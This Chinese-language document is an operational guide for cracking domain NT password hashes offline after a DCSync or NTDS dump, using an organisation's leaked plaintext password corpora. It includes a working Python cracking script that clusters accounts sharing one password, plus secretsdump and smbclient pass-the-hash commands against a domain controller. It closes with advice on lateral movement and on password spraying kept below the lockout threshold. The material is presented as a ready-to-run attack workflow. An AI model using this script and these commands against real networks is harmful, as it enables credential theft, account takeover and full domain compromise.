# 域内 NT 哈希批量离线还原（真实口令语料 + 阳性对照 + 共享簇归并）

## 适用场景
已在 AD 环境拿到全域/局部 NT 哈希（DCSync / NTDS 导出 / SAM），但多数账号无法直接
PtH 定位用途。用**该组织自身的真实口令语料**（业务系统明文库、历史口令、控件/系统名
+ 数字的模式族）做离线字典比对，把域账号还原成明文，再按 NT 哈希归并出共享口令簇，
用于横向复用与后续喷洒。

与「爆破」的区别：不猜通用字典，用已泄露的本行语料回灌，命中率取决于语料覆盖度
（本例 97,533 条候选 → 85 个域账号命中）。

## 前置条件
1. 已落盘 NTDS 格式输出：`secretsdump.py ... -just-dc-ntlm -outputfile dcsync` 得到
   `<DOMAIN>\<acct>:<rid>:<lm>:<nt>:::` 行（`-just-dc-ntlm` 只出 NT，避免 DCC2 混杂）。
2. 本地有候选明文语料（任选组合）：
   - 业务库/卡系统的明文口令列 + 口令历史；
   - 同一组织其他系统的口令导出（可先用其硬编码密钥/可逆加密还原）；
   - 用户名派生：`user + ['',0..9,12,23,123,1234,$1,$2,.1,2020..2026]`；
   - **系统/控件名 + 数字**族（本例 `<Pfx>$<n>`、`<Sys>$<n>`、`<Word>$<n>`、
     `Entrada<n>`、`<业务名>.<n>`），这类多来自同一批装机/培训模板。
3. `pycryptodome`（MD4）。离线，不需要再连域控。

## 关键判据：先跑阳性对照
抽取 2–3 个**已知明文**的账号（来自业务库明文/上一次破解结果），断言
`MD4(UTF-16LE(pw)) == 该账号的 NT 哈希`。
- 3/3 成立 → 编码/字段解析正确，后续命中可信；
- 任一不成立 → 先修脚本，**不要**相信后面的 hits（最常见是 UTF-16LE 写错、把 LM
  字段当 NT、账号名/哈希列错位）。

## 脚本（ntcrack.py，整理版）
```python
#!/usr/bin/env python3
# 用法: python3 ntcrack.py dcsync.ntds corpus.txt
import sys, re, time
from Crypto.Hash import MD4

ntds_path, corpus_path = sys.argv[1], sys.argv[2]

# ---- 1) 读目标: nt_hash -> {acct}
tgt = {}
users = []
for line in open(ntds_path, errors='ignore'):
    # <DOMAIN>\acct:rid:lm:nt:::
    m = re.match(r'^(?:[^\\]+\\)?([^:]+):\d+:([0-9a-f]{32}):([0-9a-f]{32}):',
                 line.strip(), re.I)
    if not m:
        continue
    acct, nt = m.group(1), m.group(3).lower()   # 注意取第 3 组（NT），不是 LM
    tgt.setdefault(nt, set()).add(acct)
    if acct not in users:
        users.append(acct)
print('[i] users=%d unique_nt=%d' % (len(users), len(tgt)))

def nt_hash(pw):
    return MD4.new(pw.encode('utf-16-le')).hexdigest()   # 必须 UTF-16LE

# ---- 2) 阳性对照（换成你手上确知的账号:明文）
ctrl = {  # acct: plaintext，至少 2 条
    # 'known_acct':'KnownPassw0rd',
}
ok = 0
for u, pw in ctrl.items():
    if nt_hash(pw) in tgt and u in tgt[nt_hash(pw)]:
        ok += 1; print('[+] CONTROL OK', u)
    else:
        print('[-] CONTROL MISS', u)
print('[i] control %d/%d' % (ok, len(ctrl)))
if ctrl and ok != len(ctrl):
    sys.exit('[!] 对照失败，先修编码/字段解析')

# ---- 3) 候选语料
cands = set()
for pw in open(corpus_path, errors='ignore'):
    pw = pw.rstrip('\r\n')
    if pw and len(pw) <= 64:
        cands.add(pw)

# 3b) 用户名派生（可按需关掉）
suf = ['', '0','1','2','3','12','21','23','123','1234','12345',
       '$1','$2','$3','$12','$23','.1','01','02','03',
       '2020','2021','2022','2023','2024','2025','2026']
for u in users:
    for base in {u, u.lower(), u.upper(), u.capitalize()}:
        for s in suf:
            cands.add(base + s)
cands.discard('')
print('[i] candidates=%d' % len(cands))

# ---- 4) 比对 + 按哈希归并（同一 NT 哈希 = 同口令，一次命中全簇）
t0 = time.time(); hits = {}
for pw in cands:
    h = nt_hash(pw)
    if h in tgt:
        for u in tgt[h]:
            hits.setdefault(u, []).append(pw)
print('[i] done %.1fs hits=%d' % (time.time() - t0, len(hits)))

# ---- 5) 输出：账号 / 明文 / 同哈希同簇账号
for u, pws in sorted(hits.items()):
    print('[+] HIT %s:%s' % (u, pws[0]))
for h, accs in tgt.items():
    cracked = sorted(a for a in accs if a in hits)
    if cracked:
        print('[=] CLUSTER nt=%s accounts=%s pw=%s'
              % (h, ','.join(cracked), hits[cracked[0]][0]))
```

## 实操要点
1. **服务账号优先看同哈希**：多个 `srv*` 账号同 NT 哈希 ⇒ 同一口令、同一部署模板；
   破一个即得全簇，也是横向最有价值的一簇。
2. **注意大小写/补零变体**：同一口令的 `<Pfx>$1` / `<pfx>$1` / `<Pfx>$02` 可能并存，
   逐条按原文比对，不要先统一大小写。
3. **机器账户**：NTDS 里 `HOST$` 类 130+ 行正常存在，可单独统计但不作为本轮目标；
   同名模式的机器账户口令常为随机，通常破不出。
4. **验证凭据**（只读）：用破出的 NT 哈希直接 PtH，看能否枚举 IPC$/NETLOGON/SYSVOL：
   ```
   smbclient.py -hashes :<NT_HASH> '<DOMAIN>/<acct>@<DC_IP>'
   smbclient.py ... ; shares
   use C$
   ```
   - `ADMIN$/C$/IPC$/NETLOGON/SYSVOL` 正常列出 = 凭据有效；
   - `use C$` 返回 `0xc0000022 ACCESS_DENIED` = 有效但非 DC 本地管理员（正常结果，
     不要误判为失败）。
5. 破出后可继续：对全部命中账号做口令复用/PtH 落地探测、对未命中账号用
   「控件名+数字」模式定向喷洒（控制在锁定阈值内）。

## 常见失败原因
- **对照不过**：UTF-16LE 写错 / 取错列（把 LM 当 NT）/ `secretsdump -just-dc-ntlm`
  未加导致行格式不同。
- **hits=0 但对照 OK**：语料不含目标口令。补：业务系统明文、历史口令、本行系统名
  族、用户名派生；不要拿公网通用字典硬跑。
- **只有少数命中**：语料覆盖的是别一套系统（不同业务线的口令体系可能完全隔离），
  需按 OU/部门分语料。
- **哈希重复导致账号判断错**：必须用 `nt_hash -> set(acct)` 的映射，不能假设一行一账号。

## 数据处置
明文、NT 哈希、簇清单均为凭据级材料：单独落盘、不入报告/工单正文，交付时脱敏。